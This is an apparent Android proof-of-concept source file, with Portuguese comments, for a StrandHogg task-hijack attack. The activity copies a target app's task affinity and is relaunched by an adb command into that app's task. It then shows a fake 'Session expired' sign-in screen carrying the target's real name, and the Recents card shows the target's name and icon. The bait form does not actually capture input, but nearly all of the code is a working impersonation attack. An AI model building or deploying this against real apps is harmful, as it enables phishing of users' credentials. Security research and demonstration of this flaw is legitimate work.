package dev.tapkit;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.util.Log;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

/**
 * Hijack de tarefa (StrandHogg).
 *
 * Esta activity declara, no manifesto, a MESMA taskAffinity do alvo escolhido
 * no build. Quando lancada com a tarefa do alvo ja existente, o sistema a
 * coloca na pilha daquele aplicativo: a janela aparece dentro do contexto
 * visual do alvo, e o Recentes mostra um cartao so', rotulado com o nome e o
 * icone do alvo, contendo esta tela.
 *
 * Duas telas:
 *  - controle: mostra a afinidade embutida e o botao que dispara o cenario;
 *  - isca: o formulario que o usuario ve no cartao do Recentes. O cabecalho
 *    usa o rotulo real do alvo, lido em runtime, que e' o que um atacante
 *    faria com a afinidade emprestada.
 *
 * A afinidade e' atributo de manifesto e nao pode ser trocada em runtime, por
 * isso o gerenciador mostra o comando de build por alvo.
 */
public class HijackActivity extends Activity {

    private static final String TAG = "POC-HIJACK";

    private String afinidade = "";
    private String rotuloAlvo = "";
    private boolean iscaVisivel = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            afinidade = getPackageManager()
                    .getActivityInfo(getComponentName(), 0)
                    .taskAffinity;
        } catch (Exception e) {
            Log.e(TAG, "sem taskAffinity: " + e.getMessage());
        }
        if (afinidade == null) {
            afinidade = "";
        }
        rotuloAlvo = rotuloDe(afinidade);

        // relancado com a tarefa do alvo ja' existente: e' o caso de ataque.
        // Aqui o sistema entregou esta janela dentro da pilha do alvo, entao
        // a isca entra direto, sem tela de controle.
        if (getIntent().getBooleanExtra("isca", false)) {
            mostrarIsca();
        } else {
            mostrarControle();
        }
        Log.i(TAG, "activity iniciada; taskAffinity=" + afinidade
                + "; tarefa=" + getTaskId());
    }

    /** Rotulo do app alvo, como o usuario o ve no launcher. */
    private String rotuloDe(String pkg) {
        if (pkg.isEmpty()) {
            return "the target app";
        }
        try {
            ApplicationInfo ai = getPackageManager()
                    .getApplicationInfo(pkg, 0);
            return String.valueOf(getPackageManager().getApplicationLabel(ai));
        } catch (Exception e) {
            return pkg;
        }
    }

    // ---------------------------------------------------------------- controle

    private void mostrarControle() {
        iscaVisivel = false;

        ScrollView scroll = new ScrollView(this);
        scroll.setBackground(Ui.screenBg());
        scroll.setFillViewport(true);

        LinearLayout raiz = Ui.column(this);
        int pad = Ui.dp(this, 18);
        raiz.setPadding(pad, Ui.dp(this, 18), pad, Ui.dp(this, 24));

        raiz.addView(Ui.topBar(this, "Task hijack", "StrandHogg build for this target"));

        LinearLayout card = Ui.card(this, Ui.SURFACE, Ui.STROKE);
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        clp.topMargin = Ui.dp(this, 18);
        raiz.addView(card, clp);

        card.addView(Ui.caption(this, "affinity baked into the build"));
        TextView af = Ui.mono(this, afinidade.isEmpty() ? "(empty — this build has no target)" : afinidade,
                12, afinidade.isEmpty() ? Ui.TEXT_3 : Ui.ACCENT);
        af.setPadding(0, Ui.dp(this, 6), 0, 0);
        card.addView(af);

        card.addView(Ui.text(this, "Show the bait, press Home, open Recents. Inside the target's "
                + "own task the card carries the target's name and icon, and the form inside "
                + "is this window.", 13, Ui.TEXT_2, false));
        card.setPadding(Ui.dp(this, 16), Ui.dp(this, 14), Ui.dp(this, 16), Ui.dp(this, 14));

        LinearLayout cmd = Ui.card(this, Ui.SURFACE_2, Ui.STROKE_SOFT);
        LinearLayout.LayoutParams clp2 = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        clp2.topMargin = Ui.dp(this, 10);
        raiz.addView(cmd, clp2);

        cmd.addView(Ui.caption(this, "for that card"));
        cmd.addView(Ui.text(this, "Open the target first, then relaunch with", 12, Ui.TEXT_2, false));
        TextView c1 = Ui.mono(this, "am start -n dev.tapkit/.HijackActivity --ez isca true",
                11, Ui.TEXT);
        c1.setPadding(0, Ui.dp(this, 8), 0, 0);
        cmd.addView(c1);

        TextView abrir = Ui.secondary(this, "Open the target app first (optional)", this::abrirAlvo);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = Ui.dp(this, 20);
        raiz.addView(abrir, lp);

        TextView ver = Ui.primary(this, "Show the bait screen", this::mostrarIsca);
        LinearLayout.LayoutParams vlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        vlp.topMargin = Ui.dp(this, 10);
        raiz.addView(ver, vlp);

        scroll.addView(raiz);
        setContentView(scroll);
    }

    /**
     * So' cria a tarefa do alvo. Nao traz a isca por cima: quem volta a ser a
     * primeira janela da tarefa e' o proprio alvo, e o kit fica atras. O
     * operador lanca o kit de novo depois, e e' esse segundo lancamento que
     * entra na tarefa do alvo e mostra a isca.
     */
    private void abrirAlvo() {
        Intent i = getPackageManager().getLaunchIntentForPackage(afinidade);
        if (i == null) {
            Log.w(TAG, "no launcher activity for " + afinidade);
            return;
        }
        startActivity(i);
    }

    // ------------------------------------------------------------------- isca

    /**
     * A tela que fica dentro do cartao do Recentes. Nao tem botao de controle:
     * e' a isca, e o cartao do sistema a rotula com o nome e o icone do alvo.
     */
    private void mostrarIsca() {
        if (iscaVisivel) {
            return;
        }
        iscaVisivel = true;

        FrameLayout fundo = new FrameLayout(this);
        fundo.setBackground(Ui.screenBg());

        LinearLayout coluna = Ui.column(this);
        int p = Ui.dp(this, 26);
        coluna.setPadding(p, Ui.dp(this, 64), p, Ui.dp(this, 40));

        // cabecalho: o nome do alvo, lido em runtime
        TextView marca = Ui.text(this, rotuloAlvo, 20, Ui.TEXT, true);
        marca.setGravity(Gravity.CENTER_HORIZONTAL);
        coluna.addView(marca);

        TextView selo = Ui.caption(this, "secure sign-in");
        selo.setGravity(Gravity.CENTER_HORIZONTAL);
        selo.setPadding(0, Ui.dp(this, 6), 0, Ui.dp(this, 44));
        coluna.addView(selo);

        TextView titulo = Ui.text(this, "Session expired", 26, Ui.TEXT, true);
        coluna.addView(titulo);

        TextView corpo = Ui.text(this, "For your security, sign in again to continue "
                + "where you left off.", 15, Ui.TEXT_2, false);
        corpo.setPadding(0, Ui.dp(this, 8), 0, Ui.dp(this, 30));
        coluna.addView(corpo);

        coluna.addView(campo("Email or document", false));
        coluna.addView(campo("Password", true));

        TextView acao = Ui.accent(this, "SIGN IN", () -> { });
        acao.setTextSize(16);
        LinearLayout.LayoutParams lpAcao = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lpAcao.topMargin = Ui.dp(this, 26);
        coluna.addView(acao, lpAcao);

        TextView link = Ui.text(this, "Forgot your password?", 14, Ui.ACCENT, true);
        link.setGravity(Gravity.CENTER_HORIZONTAL);
        link.setPadding(0, Ui.dp(this, 22), 0, 0);
        coluna.addView(link);

        fundo.addView(coluna, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.TOP));
        setContentView(fundo);
        Log.i(TAG, "bait screen shown under " + rotuloAlvo);
    }

    private TextView campo(String rotulo, boolean senha) {
        TextView v = Ui.text(this, rotulo, 15, Ui.TEXT_3, false);
        int px = Ui.dp(this, 16), py = Ui.dp(this, 18);
        v.setPadding(px, py, px, py);
        v.setBackground(Ui.fill(Ui.SURFACE_2, Ui.dp(this, 12), Ui.STROKE, Ui.dp(this, 1)));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = Ui.dp(this, senha ? 14 : 0);
        v.setLayoutParams(lp);
        return v;
    }
}
